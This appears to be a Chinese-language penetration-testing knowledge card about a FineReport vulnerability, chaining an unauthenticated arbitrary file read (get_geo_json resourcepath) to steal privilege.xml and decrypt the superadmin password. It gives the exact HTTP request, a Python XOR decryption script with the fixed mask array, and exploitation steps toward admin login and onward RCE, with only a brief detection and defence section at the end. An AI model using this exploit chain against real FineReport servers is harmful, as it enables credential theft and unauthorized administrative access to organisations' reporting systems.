---
id: web-java-component-finereport-getgeojson-privilegexml-password-decrypt
title: FineReport get_geo_json resourcepath 任意文件读取 privilege.xml：XOR 掩码解密 rootManagerPassword 登录数据决策系统
type: scenario
domain: web
path: web/java/component
technique: finereport-getgeojson-privilegexml-credential-decrypt
aliases:
- 帆软任意文件读取
- ReportServer get_geo_json
- privilege.xml 读取
- rootManagerPassword 解密
- FineReport 口令恢复
tags:
- java
- finereport
- arbitrary-file-read
- credential-access
- password-decrypt
- admin-panel
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V832
  verified_at: '2026-11-15T22:51:35+08:00'
  notes: 已对照原文与 8 张本地图核对：图03 ReportServer 部署页、图04 privilege.xml（releaseVersion=7.0.5，rootManagerName=posun，rootManagerPassword=___0022007c0039003b005100e3）、图05 数据决策系统注册过期、解密脚本与掩码数组、解出 123456 登录均与卡片一致；get_geo_json resourcepath 读文件与原文 URL 一致。原文只说 v8.0/v9.0 是 fr_log RCE 的影响版本（该场景已按 dedup 跳过，既有卡 web-java-component-finereport-reportserver-hsql-param-rce 覆盖同链但未含 v8.0/v9.0 字样）；文件读取本身仅见目标环境 7.0.5，未设 affected_versions。正文引用的 img/9.png 反弹 shell 截图不在本地（属 RCE 场景，不影响本卡）。未验证点：PoC 未复跑；/webroot/decision/login 入口为通用推断。dedup 候选均非同链，dup-scan 无本卡 pair。
---

## 一句话结论

FineReport 的 `ReportServer?op=chart&cmd=get_geo_json&resourcepath=<路径>` 未校验 `resourcepath`，可读取 Web 目录下任意文件；读取 `privilege.xml` 能得到 `rootManagerName` 与 `rootManagerPassword` 密文，用公开的 `PASSWORD_MASK_ARRAY = [19,78,10,15,100,213,43,23]` 对去掉前 3 个字符的十六进制串逐 4 位异或即可还原明文口令，随后登录数据决策系统后台。

## 原理

- **任意文件读取**：`op=chart` 系列的 `cmd=get_geo_json` 需要加载一个 JSON 资源文件，`resourcepath` 参数直接作为文件路径交给资源加载逻辑，未做目录限制/白名单；传 `privilege.xml` 即读取部署目录下的权限配置文件。响应正文可能被包装成空白页，需查看源代码才能看到 XML。
- **配置文件内容**：`privilege.xml` 的 `<PrivilegeManager>` 中包含 `<rootManagerName><![CDATA[posun]]></rootManagerName>` 与 `<rootManagerPassword><![CDATA[___0022007c0039003b005100e3]]></rootManagerPassword>`，即超管用户名与口令密文。
- **口令混淆算法**：密文为十六进制字符串且前 3 位固定为 `___`；去掉前 3 位后每 4 个十六进制字符转成一个整数，与 8 字节掩码数组循环异或，再转字符即明文。异或掩码是产品内固定常量，因此拿到密文即可离线还原，无需任何密钥。
- **为何有效**：超管口令用于数据决策系统后台/报表管理登录，属管理面凭据；文件读取端点通常无需登录即可访问，两段组合成完整的凭据窃取链。原文环境解出 `123456` 并成功登录；即使密码被改强，只要 `privilege.xml` 与掩码算法版本一致仍可还原。

## 触发条件

- FineReport ReportServer 可达（原文为 8080 端口部署页）；
- `op=chart&cmd=get_geo_json` 未修复/未做 `resourcepath` 白名单；
- `privilege.xml` 位于可通过 `resourcepath` 相对路径访问的位置（原文直接以 `privilege.xml` 命中）；
- 数据决策系统登录入口可达，且 rootManager 账号未被禁用/IP 限制。

## 利用步骤

1. 指纹识别 FineReport：访问 `/ReportServer` 看到「您已经成功部署了报表服务器」部署页。
2. 读取配置：`view-source:http://<target>/ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml`，在源代码中找 `rootManagerName` 与 `rootManagerPassword`。
3. 离线解密口令（掩码数组固定）：
   ```
   cipher = '___0022007c0039003b005100e3'
   PASSWORD_MASK_ARRAY = [19, 78, 10, 15, 100, 213, 43, 23]
   cipher = cipher[3:]
   pwd = ''
   for i in range(len(cipher)//4):
       c = int('0x'+cipher[i*4:(i+1)*4], 16) ^ PASSWORD_MASK_ARRAY[i % 8]
       pwd += chr(c)
   ```
4. 用 `rootManagerName` + 解出的口令登录数据决策系统（`/webroot/decision/login` 等入口），获得管理权限。
5. 结合后续 FineReport 漏洞（如 `fr_log` 参数注入 RCE、后台插件/数据连接功能）扩大影响；若后台注册码过期，至少可拿到账号名用于无会话服务的 `fr_username` 校验。

## PoC

```http
GET /ReportServer?op=chart&cmd=get_geo_json&resourcepath=privilege.xml HTTP/1.1
Host: target:8080
```

```python
# 原文解密脚本（掩码固定）
cipher = '___0022007c0039003b005100e3'
PASSWORD_MASK_ARRAY = [19, 78, 10, 15, 100, 213, 43, 23]
Password = ""
cipher = cipher[3:]
for i in range(int(len(cipher) / 4)):
    c1 = int("0x" + cipher[i * 4:(i + 1) * 4], 16)
    c2 = c1 ^ PASSWORD_MASK_ARRAY[i % 8]
    Password = Password + chr(c2)
print(Password)  # 原文示例输出 123456
```

说明：原文成功解出 `123456` 并登录数据决策系统；未在本机复跑。

## 变体与关联

- 变体：`resourcepath` 可替换为其它配置文件/日志/源码路径，形成通用任意文件读取；结合文件名可读取数据库连接配置等。
- 关联：[[web-java-component-finereport-reportserver-hsql-param-rce]]（用读到的 rootManager 用户名 + `fr_log&cmd=fg_errinfo` 走 HSQL 堆叠注入 RCE）、[[web-java-component-finereport-builtin-user-default-password]]（另一类凭据入口：内置测试用户统一 123456）、其它 FineReport 后台 SQL 注入/模板注入卡。
- 边界：`resourcepath` 被修复为白名单、`privilege.xml` 权限/路径变化、rootManager 口令轮换且算法升级时，需重新确认。

## 检测与防御

- 检测：`ReportServer?op=chart&cmd=get_geo_json&resourcepath=` 参数中出现 `privilege.xml`、`../`、绝对路径或非数据资源文件名；随后同一来源访问 `/webroot/decision/login`。
- 防御：升级 FineReport 修复 `resourcepath` 校验，仅允许固定数据资源目录；修改默认 rootManager 用户名/口令；对 `/ReportServer` 管理端做网络隔离与鉴权；WAF 拦截 `resourcepath` 中的路径分隔符与敏感文件名；监控异常登录与配置文件读取。
